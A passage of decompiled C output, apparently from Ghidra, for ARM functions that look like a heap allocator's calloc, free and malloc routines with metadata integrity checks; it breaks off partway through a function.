// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005b36c) */

void FUN_0005b310(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  undefined4 local_2c [4];
  undefined4 local_c [3];
  
  local_c[0] = param_2;
  local_c[1] = param_3;
  local_c[2] = param_4;
  iVar1 = 0;
  do {
    *(undefined4 *)((int)local_2c + iVar1) = *(undefined4 *)((int)local_c + iVar1);
    iVar1 = iVar1 + 4;
  } while (iVar1 != 0x10);
  software_interrupt(0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005b388 @ 0005b388
// ---------------------------------------------------------

undefined1 * FUN_0005b388(uint param_1,uint param_2,uint param_3)

{
  code *pcVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  int iVar4;
  undefined4 *puVar5;
  undefined8 *puVar6;
  uint uVar7;
  uint uVar8;
  int *piVar9;
  uint uVar10;
  uint uVar11;
  int *piVar12;
  int *piVar13;
  
  uVar2 = (ulonglong)param_3;
  if ((param_2 == 0) || (uVar2 = (ulonglong)param_1 * (ulonglong)param_2, (int)(uVar2 >> 0x20) == 0)
     ) {
    param_1 = param_2 * param_1;
    puVar3 = (undefined1 *)FUN_0005c234(param_1,param_2,(int)uVar2);
    if (puVar3 != (undefined1 *)0x0) {
      if (((uint)puVar3 & 0xf) != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b3cc);
        (*pcVar1)();
      }
      uVar11 = (uint)*(ushort *)(puVar3 + -2);
      if (puVar3[-4] != '\0') {
        if (uVar11 != 0) {
                    /* WARNING: Does not return */
          pcVar1 = (code *)software_udf(0,0x5b3ec);
          (*pcVar1)();
        }
        uVar11 = *(uint *)(puVar3 + -8);
        if ((int)uVar11 < 0x10000) {
                    /* WARNING: Does not return */
          pcVar1 = (code *)software_udf(0,0x5b3fc);
          (*pcVar1)();
        }
      }
      uVar10 = (byte)puVar3[-3] & 0x1f;
      uVar7 = *(uint *)(puVar3 + uVar11 * -0x10 + -0x10);
      if (*(uint **)(uVar7 + 8) != (uint *)(puVar3 + uVar11 * -0x10 + -0x10)) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b418);
        (*pcVar1)();
      }
      if ((*(uint *)(uVar7 + 0x14) & 0x1f) < uVar10) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b42c);
        (*pcVar1)();
      }
      if ((*(uint *)(uVar7 + 0xc) & 1 << uVar10) != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b444);
        (*pcVar1)();
      }
      if ((*(uint *)(uVar7 + 0x10) & 1 << uVar10) != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b454);
        (*pcVar1)();
      }
      if (*(int *)(uVar7 & 0xfffff000) != DAT_00087028 ||
          ((int *)(uVar7 & 0xfffff000))[1] != DAT_0008702c) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b484);
        (*pcVar1)();
      }
      uVar8 = (uint)(*(int *)(uVar7 + 0x14) << 0x14) >> 0x1a;
      if (uVar8 < 0x30) {
        if ((int)uVar11 < (int)(*(ushort *)(&DAT_000261e8 + uVar8 * 2) * uVar10)) {
                    /* WARNING: Does not return */
          pcVar1 = (code *)software_udf(0,0x5b4b4);
          (*pcVar1)();
        }
        if ((int)((uVar10 + 1) * (uint)*(ushort *)(&DAT_000261e8 + uVar8 * 2)) <= (int)uVar11) {
                    /* WARNING: Does not return */
          pcVar1 = (code *)software_udf(0,0x5b4d8);
          (*pcVar1)();
        }
      }
      else if (uVar8 != 0x3f) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b4f0);
        (*pcVar1)();
      }
      uVar7 = *(uint *)(uVar7 + 0x14);
      if ((0xfff < uVar7) && ((uVar7 >> 4 & 0xffffff00) - 1 < uVar11)) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b514);
        (*pcVar1)();
      }
      if ((uVar7 & 0xc00) != 0xc00) {
        if ((uVar7 < 0x1000) || ((uVar7 & 0x1f) != 0)) {
          uVar11 = (uVar7 << 0x14) >> 0x1a;
          if (*(ushort *)(&DAT_000261e8 + uVar11 * 2) < *(ushort *)(&DAT_000261e8 + uVar11 * 2)) {
            return puVar3;
          }
        }
        else if ((uVar7 & 0xfffff000) - 0x10 <
                 (uint)*(ushort *)(&DAT_000261e8 + ((uVar7 << 0x14) >> 0x1a) * 2) << 4) {
          return puVar3;
        }
        if (0xfff < param_1) {
          piVar12 = (int *)(puVar3 + param_1);
          uVar11 = (uint)piVar12 & 0xfff;
          piVar9 = (int *)((int)piVar12 - uVar11);
joined_r0x0005b668:
          if (uVar11 != 0) {
            *(undefined1 *)piVar9 = 0;
            *(undefined1 *)((int)piVar12 + -1) = 0;
            if (2 < uVar11) {
              *(undefined2 *)((int)piVar9 + 1) = 0;
              *(undefined2 *)((int)piVar12 + -3) = 0;
              if (6 < uVar11) {
                *(undefined1 *)((int)piVar9 + 3) = 0;
                *(undefined1 *)(piVar12 + -1) = 0;
                if (8 < uVar11) {
                  uVar11 = uVar11 - (-(int)piVar9 & 3U) & 0xfffffffc;
                  puVar5 = (undefined4 *)((int)piVar9 + (-(int)piVar9 & 3U));
                  *puVar5 = 0;
                  *(undefined4 *)((int)puVar5 + (uVar11 - 4)) = 0;
                  if (8 < uVar11) {
                    puVar5[1] = 0;
                    puVar5[2] = 0;
                    *(undefined4 *)((int)puVar5 + (uVar11 - 0xc)) = 0;
                    *(undefined4 *)((int)puVar5 + (uVar11 - 8)) = 0;
                    if (0x18 < uVar11) {
                      *(undefined8 *)(puVar5 + 3) = 0;
                      *(undefined8 *)(puVar5 + 5) = 0;
                      *(undefined8 *)((int)puVar5 + (uVar11 - 0x1c)) = 0;
                      *(undefined8 *)((int)puVar5 + (uVar11 - 0x14)) = 0;
                      uVar7 = (uint)puVar5 & 4 | 0x18;
                      uVar11 = uVar11 - uVar7;
                      if (0x1f < uVar11) {
                        puVar6 = (undefined8 *)((int)puVar5 + uVar7);
                        do {
                          *puVar6 = 0;
                          puVar6[1] = 0;
                          uVar11 = uVar11 - 0x20;
                          puVar6[2] = 0;
                          puVar6[3] = 0;
                          puVar6 = puVar6 + 4;
                        } while (0x1f < uVar11);
                      }
                    }
                  }
                }
              }
            }
          }
          while (param_1 = (int)piVar9 - (int)puVar3, 0xfff < param_1) {
            piVar13 = piVar9 + -0x400;
            uVar11 = 0x1000;
            piVar12 = piVar9;
            do {
              if ((piVar12[-4] != 0 || piVar12[-2] != 0) || (piVar12[-3] != 0 || piVar12[-1] != 0))
              {
                piVar9 = (int *)((int)piVar12 - uVar11);
                goto joined_r0x0005b668;
              }
              uVar11 = uVar11 - 0x10;
              piVar9 = piVar13;
              piVar12 = piVar12 + -4;
            } while (uVar11 != 0);
          }
        }
        if (param_1 != 0) {
          *puVar3 = 0;
          puVar3[param_1 - 1] = 0;
          if (2 < param_1) {
            *(undefined2 *)(puVar3 + 1) = 0;
            *(undefined2 *)(puVar3 + (param_1 - 3)) = 0;
            if (6 < param_1) {
              puVar3[3] = 0;
              puVar3[param_1 - 4] = 0;
              if (8 < param_1) {
                puVar5 = (undefined4 *)(puVar3 + (-(int)puVar3 & 3U));
                *puVar5 = 0;
                uVar11 = param_1 - (-(int)puVar3 & 3U) & 0xfffffffc;
                *(undefined4 *)((int)puVar5 + (uVar11 - 4)) = 0;
                if (8 < uVar11) {
                  puVar5[1] = 0;
                  puVar5[2] = 0;
                  *(undefined4 *)((int)puVar5 + (uVar11 - 0xc)) = 0;
                  *(undefined4 *)((int)puVar5 + (uVar11 - 8)) = 0;
                  if (0x18 < uVar11) {
                    *(undefined8 *)(puVar5 + 3) = 0;
                    *(undefined8 *)(puVar5 + 5) = 0;
                    *(undefined8 *)((int)puVar5 + (uVar11 - 0x1c)) = 0;
                    *(undefined8 *)((int)puVar5 + (uVar11 - 0x14)) = 0;
                    uVar7 = (uint)puVar5 & 4 | 0x18;
                    uVar11 = uVar11 - uVar7;
                    if (0x1f < uVar11) {
                      puVar6 = (undefined8 *)((int)puVar5 + uVar7);
                      do {
                        *puVar6 = 0;
                        puVar6[1] = 0;
                        uVar11 = uVar11 - 0x20;
                        puVar6[2] = 0;
                        puVar6[3] = 0;
                        puVar6 = puVar6 + 4;
                      } while (0x1f < uVar11);
                    }
                  }
                }
              }
            }
          }
        }
      }
      return puVar3;
    }
  }
  else {
    iVar4 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar4 + -0x5c) = 0xc;
  }
  return (undefined1 *)0x0;
}


// ---------------------------------------------------------
// Function: thunk_FUN_0005b784 @ 0005b77c
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005b960) */

undefined4 * thunk_FUN_0005b784(undefined4 *param_1)

{
  code *pcVar1;
  byte bVar2;
  undefined4 *puVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  uint uVar7;
  uint *puVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  bool bVar12;
  undefined4 *puStack_20;
  int iStack_1c;
  
  if (param_1 != (undefined4 *)0x0) {
    puVar3 = (undefined4 *)FUN_0005b9d4();
    bVar2 = *(byte *)((int)param_1 + -3);
    uVar4 = puVar3[5];
    uVar11 = bVar2 & 0x1f;
    if ((uVar4 < 0x1000) || ((uVar4 & 0x1f) != 0)) {
      iVar5 = (uint)*(ushort *)(&DAT_000261e8 + ((uVar4 << 0x14) >> 0x1a) * 2) << 4;
    }
    else {
      iVar5 = (uVar4 & 0xfffff000) - 0x10;
    }
    iVar5 = iVar5 * uVar11 + puVar3[2] + iVar5;
    uVar4 = (uint)(bVar2 >> 5);
    pcVar6 = (char *)(iVar5 + 0xc);
    if (0x9f < bVar2) {
      if (uVar4 != 5) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b9a4);
        (*pcVar1)();
      }
      uVar4 = *(uint *)(iVar5 + 8);
      if (uVar4 < 5) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b9b4);
        (*pcVar1)();
      }
      if (*(char *)(iVar5 + 7) != '\0') {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b81c);
        (*pcVar1)();
      }
    }
    if ((uint)((int)pcVar6 - (int)param_1) < uVar4) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5b82c);
      (*pcVar1)();
    }
    if (pcVar6[-uVar4] != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5b83c);
      (*pcVar1)();
    }
    if (*pcVar6 != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5b84c);
      (*pcVar1)();
    }
    uVar7 = puVar3[5];
    *(undefined2 *)((int)param_1 + -2) = 0;
    *(undefined1 *)((int)param_1 + -3) = 0xff;
    uVar4 = 1 << uVar11;
    while( true ) {
      uVar9 = puVar3[4];
      uVar10 = puVar3[3] | uVar9;
      if ((uVar10 & uVar4) != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b8d0);
        (*pcVar1)();
      }
      if (uVar9 != 0) {
        uVar10 = uVar10 + uVar4;
      }
      if (uVar9 == 0 || uVar10 == (2 << (uVar7 & 0x1f)) - 1U) break;
      if (DAT_000873ab == '\0') {
        puVar3[4] = uVar9 + uVar4;
        return puVar3;
      }
      DataMemoryBarrier(0xb);
      while (puVar8 = puVar3 + 4, *puVar8 == uVar9) {
        bVar12 = (bool)hasExclusiveAccess(puVar8);
        if (bVar12) {
          *puVar8 = uVar9 + uVar4;
          DataMemoryBarrier(0xb);
          return puVar3;
        }
      }
      DataMemoryBarrier(0xb);
    }
    if (DAT_000873ab != '\0') {
      FUN_00062e24(&DAT_00087274);
    }
    FUN_0005bb24(&puStack_20,puVar3,uVar11);
    param_1 = DAT_00087274;
    if (DAT_00087274 == (undefined4 *)0xffffffff ||
        (int)DAT_00087274 + 1 < 0 != SCARRY4((int)DAT_00087274,1)) {
      DataMemoryBarrier(0xb);
      do {
        puVar3 = (undefined4 *)((int)DAT_00087274 + 0x7fffffff);
        bVar12 = (bool)hasExclusiveAccess(0x87274);
      } while (!bVar12);
      bVar12 = DAT_00087274 != (undefined4 *)0x80000001;
      DataMemoryBarrier(0xb);
      DAT_00087274 = puVar3;
      if (bVar12) {
        software_interrupt(0);
        param_1 = &DAT_00087274;
      }
    }
    if (iStack_1c != 0) {
      iVar5 = coproc_movefrom_User_R_Thread_and_Process_ID();
      software_interrupt(0);
      *(undefined4 *)(iVar5 + -0x5c) = *(undefined4 *)(iVar5 + -0x5c);
      param_1 = puStack_20;
    }
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: thunk_FUN_0005c234 @ 0005b780
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005c630) */
/* WARNING: Removing unreachable block (ram,0x0005c2a4) */
/* WARNING: Removing unreachable block (ram,0x0005c4c0) */
/* WARNING: Removing unreachable block (ram,0x0005c554) */
/* WARNING: Removing unreachable block (ram,0x0005c4e4) */
/* WARNING: Removing unreachable block (ram,0x0005c2b0) */

longlong thunk_FUN_0005c234(undefined *param_1)

{
  code *pcVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  undefined *puVar14;
  int iVar15;
  bool bVar16;
  
  if ((undefined *)0x7fffeffe < param_1) {
    uVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(uVar8 - 0x5c) = 0xc;
    return (ulonglong)uVar8 << 0x20;
  }
  if (param_1 < &UNK_0001ffec) {
    uVar8 = (uint)(param_1 + 3) >> 4;
    if ((undefined *)0x9c < param_1) {
      iVar6 = 0x7a;
      if (uVar8 < *(ushort *)(&DAT_000261e8 + (LZCOUNT(uVar8 + 1) * -4 + 0x79) * 2)) {
        iVar6 = 0x78;
      }
      uVar10 = iVar6 + LZCOUNT(uVar8 + 1) * -4;
      bVar16 = *(ushort *)(&DAT_000261e8 + uVar10 * 2) <= uVar8;
      uVar8 = uVar10;
      if (bVar16) {
        uVar8 = uVar10 | 1;
      }
    }
    if (DAT_000873ab != '\0') {
      FUN_00062e24(&DAT_00087274);
    }
    iVar6 = *(int *)(&DAT_00087058 + uVar8 * 4);
    if ((((iVar6 == 0) && (3 < (int)uVar8)) && ((int)uVar8 < 0x20)) && (uVar8 != 6)) {
      if (((uVar8 & 1) == 0) && (*(int *)(&DAT_00087118 + uVar8 * 4) == 0)) {
        iVar6 = (uVar8 | 1) * 4;
        iVar15 = *(int *)(&DAT_00087058 + iVar6);
        uVar10 = *(uint *)(&DAT_00087118 + iVar6);
        if (iVar15 == 0) {
LAB_0005c594:
          uVar10 = uVar10 + 3;
        }
        else {
          bVar16 = *(int *)(iVar15 + 0xc) == 0;
          if (bVar16) {
            iVar15 = *(int *)(iVar15 + 0x10);
          }
          if (bVar16 && iVar15 == 0) goto LAB_0005c594;
        }
        if (uVar10 < 0xd) {
          uVar8 = uVar8 | 1;
        }
        iVar6 = *(int *)(&DAT_00087058 + uVar8 * 4);
        goto LAB_0005c5a8;
      }
    }
    else {
LAB_0005c5a8:
      if (iVar6 == 0) {
        iVar6 = 0;
        uVar10 = 0;
      }
      else {
        uVar10 = *(uint *)(iVar6 + 0xc);
      }
      uVar9 = uVar10 & -uVar10;
      if (uVar9 != 0) {
        *(uint *)(iVar6 + 0xc) = uVar10 - uVar9;
        bVar3 = (byte)uVar9;
        bVar4 = (byte)(uVar9 >> 8);
        bVar5 = (byte)(uVar9 >> 0x10);
        bVar2 = (byte)(uVar9 >> 0x18);
        iVar15 = LZCOUNT((uint)(byte)((((((((bVar3 & 1) << 1 | bVar3 >> 1 & 1) << 1 | bVar3 >> 2 & 1
                                          ) << 1 | bVar3 >> 3 & 1) << 1 | bVar3 >> 4 & 1) << 1 |
                                       bVar3 >> 5 & 1) << 1 | bVar3 >> 6 & 1) << 1 | bVar3 >> 7) <<
                         0x18 | (uint)(byte)((((((((bVar4 & 1) << 1 | bVar4 >> 1 & 1) << 1 |
                                                 bVar4 >> 2 & 1) << 1 | bVar4 >> 3 & 1) << 1 |
                                               bVar4 >> 4 & 1) << 1 | bVar4 >> 5 & 1) << 1 |
                                             bVar4 >> 6 & 1) << 1 | bVar4 >> 7) << 0x10 |
                         (uint)(byte)((((((((bVar5 & 1) << 1 | bVar5 >> 1 & 1) << 1 | bVar5 >> 2 & 1
                                          ) << 1 | bVar5 >> 3 & 1) << 1 | bVar5 >> 4 & 1) << 1 |
                                       bVar5 >> 5 & 1) << 1 | bVar5 >> 6 & 1) << 1 | bVar5 >> 7) <<
                         8 | (uint)(byte)((((((((bVar2 & 1) << 1 | bVar2 >> 1 & 1) << 1 |
                                              bVar2 >> 2 & 1) << 1 | bVar2 >> 3 & 1) << 1 |
                                            bVar2 >> 4 & 1) << 1 | bVar2 >> 5 & 1) << 1 |
                                          bVar2 >> 6 & 1) << 1 | bVar2 >> 7));
        goto LAB_0005c5d4;
      }
    }
    iVar15 = FUN_0005c760(uVar8,param_1);
    if (iVar15 == -1 || iVar15 + 1 < 0 != SCARRY4(iVar15,1)) {
      iVar7 = 0;
      if (DAT_00087274 != 0xffffffff && (int)(DAT_00087274 + 1) < 0 == SCARRY4(DAT_00087274,1)) {
        return 0x8723800000000;
      }
      DataMemoryBarrier(0xb);
      do {
        uVar8 = DAT_00087274 + 0x7fffffff;
        bVar16 = (bool)hasExclusiveAccess(0x87274);
      } while (!bVar16);
      bVar16 = DAT_00087274 != 0x80000001;
      DataMemoryBarrier(0xb);
      uVar10 = DAT_00087274;
      DAT_00087274 = uVar8;
      if (bVar16) {
        puVar14 = (undefined *)0x81;
        software_interrupt(0);
LAB_0005c560:
        return ZEXT48(puVar14) << 0x20;
      }
      goto LAB_0005c75c;
    }
    iVar6 = *(int *)(&DAT_00087058 + uVar8 * 4);
  }
  else {
    puVar14 = param_1 + 0x14;
    software_interrupt(0);
    if (DAT_000873ab != '\0') {
      FUN_00062e24(&DAT_00087274,puVar14,3,0x22);
    }
    if (DAT_00087218 == -1) {
      DAT_000871d8 = 0;
      DAT_000871e0 = 0;
      DAT_000871e8 = 0;
      DAT_000871f0 = 0;
      DAT_00087218 = '\x01';
      iVar6 = FUN_0005bef4();
    }
    else {
      DAT_00087218 = DAT_00087218 + '\x01';
      iVar6 = FUN_0005bef4();
    }
    if (iVar6 == 0) {
      if (DAT_00087274 == 0xffffffff || (int)(DAT_00087274 + 1) < 0 != SCARRY4(DAT_00087274,1)) {
        DataMemoryBarrier(0xb);
        do {
          uVar8 = DAT_00087274 + 0x7fffffff;
          bVar16 = (bool)hasExclusiveAccess(0x87274);
        } while (!bVar16);
        bVar16 = DAT_00087274 != 0x80000001;
        DataMemoryBarrier(0xb);
        DAT_00087274 = uVar8;
        if (bVar16) {
          software_interrupt(0);
        }
      }
      software_interrupt(0);
      goto LAB_0005c560;
    }
    iVar15 = 0;
    *(undefined4 *)(iVar6 + 8) = 0;
    *(undefined4 *)(iVar6 + 0x10) = 0;
    iRam00000000 = iVar6;
    *(undefined4 *)(iVar6 + 0xc) = 0;
    *(uint *)(iVar6 + 0x14) = (uint)(param_1 + 0x1013) & 0xfffff000 | 0xfe0;
    DAT_00087034 = DAT_00087034 + 1;
  }
LAB_0005c5d4:
  uVar8 = DAT_00087034 & 0xff;
  if (DAT_00087274 == 0xffffffff || (int)(DAT_00087274 + 1) < 0 != SCARRY4(DAT_00087274,1)) {
    DataMemoryBarrier(0xb);
    do {
      uVar10 = DAT_00087274 + 0x7fffffff;
      bVar16 = (bool)hasExclusiveAccess(0x87274);
    } while (!bVar16);
    bVar16 = DAT_00087274 != 0x80000001;
    DataMemoryBarrier(0xb);
    DAT_00087274 = uVar10;
    if (bVar16) {
      software_interrupt(0);
    }
  }
  uVar10 = *(uint *)(iVar6 + 0x14);
  if ((uVar10 < 0x1000) || ((uVar10 & 0x1f) != 0)) {
    iVar11 = (uint)*(ushort *)(&DAT_000261e8 + ((uVar10 << 0x14) >> 0x1a) * 2) << 4;
  }
  else {
    iVar11 = (uVar10 & 0xfffff000) - 0x10;
  }
  iVar13 = iVar11 * iVar15 + *(int *)(iVar6 + 8);
  uVar10 = (iVar11 - (int)param_1) - 4;
  iVar12 = iVar13 + 0x10;
  if (*(char *)(iVar13 + 0xd) != '\0') {
    uVar8 = *(ushort *)(iVar13 + 0xe) + 1;
  }
  uVar9 = uVar10 >> 4;
  uVar8 = uVar8 & 0xff;
  if (*(char *)(iVar13 + 0xc) != '\0') {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c6ac);
    (*pcVar1)();
  }
  if (uVar9 < uVar8) {
    uVar10 = uVar9 | uVar10 >> 5;
    uVar10 = uVar10 | uVar10 >> 2;
    uVar8 = uVar8 & (uVar10 | uVar10 >> 4);
    if (uVar9 < uVar8) {
      uVar8 = uVar8 + ~uVar9;
    }
    if (uVar9 < uVar8) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c6dc);
      (*pcVar1)();
    }
  }
  iVar7 = iVar12;
  if (uVar8 != 0) {
    *(undefined1 *)(iVar13 + 0xd) = 0xe0;
    iVar7 = iVar12 + uVar8 * 0x10;
    *(short *)(iVar13 + 0xe) = (short)uVar8;
  }
  iVar12 = iVar12 + iVar11;
  if (uVar8 != 0) {
    *(undefined1 *)(iVar7 + -4) = 0;
  }
  iVar6 = *(int *)(iVar6 + 8);
  *(char *)(iVar7 + -3) = (char)iVar15;
  *(short *)(iVar7 + -2) = (short)((iVar7 - iVar6) - 0x10U >> 4);
  iVar6 = (iVar12 + -4) - (int)(param_1 + iVar7);
  if (iVar6 == 0) {
    iVar6 = 0;
  }
  else {
    *(undefined1 *)((iVar12 + -4) - iVar6) = 0;
    if (4 < iVar6) {
      *(int *)(iVar12 + -8) = iVar6;
      iVar6 = 5;
      *(undefined1 *)(iVar12 + -9) = 0;
    }
  }
  uVar10 = *(byte *)(iVar7 + -3) & 0x1f | iVar6 << 5;
  *(char *)(iVar7 + -3) = (char)uVar10;
LAB_0005c75c:
  return CONCAT44(uVar10,iVar7);
}


// ---------------------------------------------------------
// Function: FUN_0005b784 @ 0005b784
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005b960) */

undefined4 * FUN_0005b784(undefined4 *param_1)

{
  code *pcVar1;
  byte bVar2;
  undefined4 *puVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  uint uVar7;
  uint *puVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  bool bVar12;
  undefined4 *local_20;
  int local_1c;
  
  if (param_1 != (undefined4 *)0x0) {
    puVar3 = (undefined4 *)FUN_0005b9d4();
    bVar2 = *(byte *)((int)param_1 + -3);
    uVar4 = puVar3[5];
    uVar11 = bVar2 & 0x1f;
    if ((uVar4 < 0x1000) || ((uVar4 & 0x1f) != 0)) {
      iVar5 = (uint)*(ushort *)(&DAT_000261e8 + ((uVar4 << 0x14) >> 0x1a) * 2) << 4;
    }
    else {
      iVar5 = (uVar4 & 0xfffff000) - 0x10;
    }
    iVar5 = iVar5 * uVar11 + puVar3[2] + iVar5;
    uVar4 = (uint)(bVar2 >> 5);
    pcVar6 = (char *)(iVar5 + 0xc);
    if (0x9f < bVar2) {
      if (uVar4 != 5) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b9a4);
        (*pcVar1)();
      }
      uVar4 = *(uint *)(iVar5 + 8);
      if (uVar4 < 5) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b9b4);
        (*pcVar1)();
      }
      if (*(char *)(iVar5 + 7) != '\0') {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b81c);
        (*pcVar1)();
      }
    }
    if ((uint)((int)pcVar6 - (int)param_1) < uVar4) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5b82c);
      (*pcVar1)();
    }
    if (pcVar6[-uVar4] != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5b83c);
      (*pcVar1)();
    }
    if (*pcVar6 != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5b84c);
      (*pcVar1)();
    }
    uVar7 = puVar3[5];
    *(undefined2 *)((int)param_1 + -2) = 0;
    *(undefined1 *)((int)param_1 + -3) = 0xff;
    uVar4 = 1 << uVar11;
    while( true ) {
      uVar9 = puVar3[4];
      uVar10 = puVar3[3] | uVar9;
      if ((uVar10 & uVar4) != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5b8d0);
        (*pcVar1)();
      }
      if (uVar9 != 0) {
        uVar10 = uVar10 + uVar4;
      }
      if (uVar9 == 0 || uVar10 == (2 << (uVar7 & 0x1f)) - 1U) break;
      if (DAT_000873ab == '\0') {
        puVar3[4] = uVar9 + uVar4;
        return puVar3;
      }
      DataMemoryBarrier(0xb);
      while (puVar8 = puVar3 + 4, *puVar8 == uVar9) {
        bVar12 = (bool)hasExclusiveAccess(puVar8);
        if (bVar12) {
          *puVar8 = uVar9 + uVar4;
          DataMemoryBarrier(0xb);
          return puVar3;
        }
      }
      DataMemoryBarrier(0xb);
    }
    if (DAT_000873ab != '\0') {
      FUN_00062e24(&DAT_00087274);
    }
    FUN_0005bb24(&local_20,puVar3,uVar11);
    param_1 = DAT_00087274;
    if (DAT_00087274 == (undefined4 *)0xffffffff ||
        (int)DAT_00087274 + 1 < 0 != SCARRY4((int)DAT_00087274,1)) {
      DataMemoryBarrier(0xb);
      do {
        puVar3 = (undefined4 *)((int)DAT_00087274 + 0x7fffffff);
        bVar12 = (bool)hasExclusiveAccess(0x87274);
      } while (!bVar12);
      bVar12 = DAT_00087274 != (undefined4 *)0x80000001;
      DataMemoryBarrier(0xb);
      DAT_00087274 = puVar3;
      if (bVar12) {
        software_interrupt(0);
        param_1 = &DAT_00087274;
      }
    }
    if (local_1c != 0) {
      iVar5 = coproc_movefrom_User_R_Thread_and_Process_ID();
      software_interrupt(0);
      *(undefined4 *)(iVar5 + -0x5c) = *(undefined4 *)(iVar5 + -0x5c);
      param_1 = local_20;
    }
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_0005b9d4 @ 0005b9d4
// ---------------------------------------------------------

void FUN_0005b9d4(uint param_1)

{
  code *pcVar1;
  uint uVar2;
  uint *puVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  if ((param_1 & 0xf) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5b9dc);
    (*pcVar1)();
  }
  uVar6 = (uint)*(ushort *)(param_1 - 2);
  if (*(char *)(param_1 - 4) != '\0') {
    if (uVar6 != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5ba00);
      (*pcVar1)();
    }
    uVar6 = *(uint *)(param_1 - 8);
    if ((int)uVar6 < 0x10000) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5ba10);
      (*pcVar1)();
    }
  }
  uVar5 = *(byte *)(param_1 - 3) & 0x1f;
  puVar3 = (uint *)(param_1 + uVar6 * -0x10 + -0x10);
  uVar2 = *puVar3;
  if (*(uint **)(uVar2 + 8) != puVar3) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5ba2c);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar2 + 0x14) & 0x1f) < uVar5) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5ba40);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar2 + 0xc) & 1 << uVar5) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5ba58);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar2 + 0x10) & 1 << uVar5) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5ba68);
    (*pcVar1)();
  }
  if (*(int *)(uVar2 & 0xfffff000) != DAT_00087028 ||
      ((int *)(uVar2 & 0xfffff000))[1] != DAT_0008702c) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5ba94);
    (*pcVar1)();
  }
  uVar4 = (uint)(*(int *)(uVar2 + 0x14) << 0x14) >> 0x1a;
  if (uVar4 < 0x30) {
    if ((int)uVar6 < (int)(*(ushort *)(&DAT_000261e8 + uVar4 * 2) * uVar5)) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5bac4);
      (*pcVar1)();
    }
    if ((int)((uVar5 + 1) * (uint)*(ushort *)(&DAT_000261e8 + uVar4 * 2)) <= (int)uVar6) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5bae8);
      (*pcVar1)();
    }
  }
  else if (uVar4 != 0x3f) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5baf8);
    (*pcVar1)();
  }
  if (*(uint *)(uVar2 + 0x14) < 0x1000) {
    return;
  }
  if (uVar6 <= (*(uint *)(uVar2 + 0x14) >> 4 & 0xffffff00) - 1) {
    return;
  }
  software_udf(0,0x5bb1c);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005bb24 @ 0005bb24
// ---------------------------------------------------------

void FUN_0005bb24(int *param_1,int *param_2,uint param_3)

{
  code *pcVar1;
  undefined4 uVar2;
  int *piVar3;
  byte bVar4;
  uint uVar5;
  int *piVar6;
  uint uVar7;
  uint *puVar8;
  uint uVar9;
